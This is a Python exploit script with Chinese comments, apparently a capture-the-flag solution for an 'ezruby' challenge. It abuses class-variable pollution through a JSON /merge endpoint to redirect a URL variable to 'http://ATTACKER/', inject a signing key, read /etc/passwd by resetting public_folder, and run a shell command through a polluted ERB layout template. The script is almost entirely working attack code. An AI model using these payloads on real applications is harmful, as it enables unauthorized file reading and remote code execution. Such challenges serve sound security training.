#!/usr/bin/env python3
# ezruby 类变量污染利用脚本（骨架）
# 用法: python solve.py http://TARGET:8888
import json
import sys
import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else 'http://127.0.0.1:8888'

def merge(payload: dict, times: int = 1):
    for _ in range(times):
        requests.post(BASE + '/merge',
                      headers={'Content-Type': 'application/json'},
                      data=json.dumps(payload),
                      timeout=5)

def check():
    return requests.get(BASE + '/check-infected-vars', timeout=5).text

# 1) 直接污染 Person 的类变量 @@url
merge({"class": {"superclass": {"url": "http://ATTACKER/"}}})
print('[*] after url pollution:', check())

# 2) 任意类污染：subclasses.sample 随机取到 KeySigner
merge({"class": {"superclass": {"superclass": {"subclasses": {
    "sample": {"signing_key": "injected-signing-key"}}}}}}, times=1000)
print('[*] after signing_key pollution:', check())

# 3) 两层 sample 命中 JSONMergerApp，改 public_folder 做任意文件读
merge({"class": {"superclass": {"superclass": {"subclasses": {"sample": {
    "subclasses": {"sample": {"public_folder": "/"}}}}}}}}, times=1000)
print('[*] try LFI:', requests.get(BASE + '/etc/passwd', timeout=5).status_code)

# 4) 污染 templates.layout 触发 RCE（layout 不含被过滤的 h 与反斜杠）
infected = {"templates": {"layout": "<%= `id` %>"}}
payload = ('{"class":{"superclass":{"superclass":{"subclasses":{"sample":'
           '{"subclasses":{"sample":' + json.dumps(infected) + '}}}}}}}')
for _ in range(1000):
    requests.post(BASE + '/merge',
                  headers={'Content-Type': 'application/json'},
                  data=payload, timeout=5)
print('[*] trigger:', requests.get(BASE + '/', timeout=5).text[:500])
